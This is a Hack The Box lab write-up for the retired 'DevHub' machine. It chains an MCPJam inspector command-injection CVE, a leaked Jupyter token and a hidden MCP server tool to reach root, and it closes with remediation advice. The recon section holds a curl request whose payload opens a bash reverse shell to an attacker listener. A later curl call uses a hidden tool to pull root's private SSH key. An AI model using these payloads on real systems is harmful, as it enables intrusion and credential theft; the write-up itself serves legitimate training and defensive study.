# DevHub — HackTheBox Writeup

**Platform:** Hack The Box · **OS:** Linux · **Difficulty:** Medium · Retired 10 Oct 2026

> Written from public sources after the machine retired — I did not record my own run of this box. Credit to [0xdf's DevHub walkthrough](https://0xdf.gitlab.io/2026/10/10/htb-devhub.html) for the research this write-up is based on. Flags are left out, per Hack The Box's rules. Replace example IPs and the listener address with your own.

---

## Summary

DevHub is built around MCP (Model Context Protocol) servers — the interface AI agents use to reach tools. An MCPJam inspector is exposed on all interfaces and has an unauthenticated endpoint that launches a process from an attacker-supplied command (CVE-2026-23744), giving RCE. From there, a Jupyter Lab instance bound to localhost has its access token sitting in the systemd service file and the process list; tunnelling in pivots to the next user, who holds the API key for an internal MCP server running as root. That server has an undocumented tool that dumps root's SSH key.

| Stage | Technique |
|---|---|
| Foothold | MCPJam RCE (CVE-2026-23744) → shell as `mcp-dev` |
| User | Jupyter token in service file → pivot to `analyst` |
| Root | Internal MCP `_admin_dump` tool leaks root's SSH key |

---

## Recon

```bash
nmap -p- --min-rate 10000 10.129.x.x
```

Three ports: SSH (22), HTTP (80) and 6274. Port 80 redirects to `devhub.htb` (add it to `/etc/hosts`) and is a static portal naming three services — an MCP Inspector, an internal Jupyter on 8888, and a Git server. Port 6274 hosts **MCPJam**, version **1.4.2**.

## Foothold — MCPJam RCE (CVE-2026-23744)

CVE-2026-23744 (CVSS 9.8) affects MCPJam inspector 1.4.2 and earlier. It binds to `0.0.0.0` by default, and its `/api/mcp/connect` endpoint takes a command and arguments to launch a local MCP server, running them without validation.

```bash
curl -k http://devhub.htb:6274/api/mcp/connect \
  -H "Content-Type: application/json" \
  --data '{"serverConfig":{"command":"bash","args":["-c","bash -i >& /dev/tcp/10.10.x.x/443 0>&1"],"env":{}},"serverId":"x"}'
```

That returns a shell as `mcp-dev`. Drop an SSH key into `~/.ssh/authorized_keys` for stable access.

## User — Jupyter token to `analyst`

A Jupyter service listens on localhost:8888. Its systemd unit and the process list both expose the access token:

```bash
cat /etc/systemd/system/jupyter.service
ps auxww | grep -i jupyter
```

The service runs as `analyst`. Tunnel in (`ssh -L 8888:localhost:8888 ...`), open `localhost:8888`, enter the token, and use Jupyter's built-in **Terminal** to get a shell as `analyst`. `user.txt` is in their home directory.

## Root — undocumented MCP tool

`analyst` holds `.opsmcp_key`. A second MCP server, `/opt/opsmcp/server.py`, runs as root on localhost:5000 and is a Flask app whose source `analyst` can read. Besides its visible tools, it has hidden ones — `ops._admin_dump` reads root's private SSH key when called with the right arguments:

```bash
curl http://127.0.0.1:5000/tools/call \
  -H 'X-API-Key: <key-from-.opsmcp_key>' \
  -H 'Content-Type: application/json' \
  -d '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":"true"}}'
```

Save the returned key with `600` permissions and SSH in as root for `root.txt`.

## How to fix it

- Upgrade MCPJam to 1.4.3+ and bind development tools to `127.0.0.1`, never `0.0.0.0`.
- Don't put access tokens in world-readable service files or on process command lines; pass secrets through environment files or a secrets manager.
- Remove hidden/debug tools from production MCP servers, and never expose a tool that returns private keys.
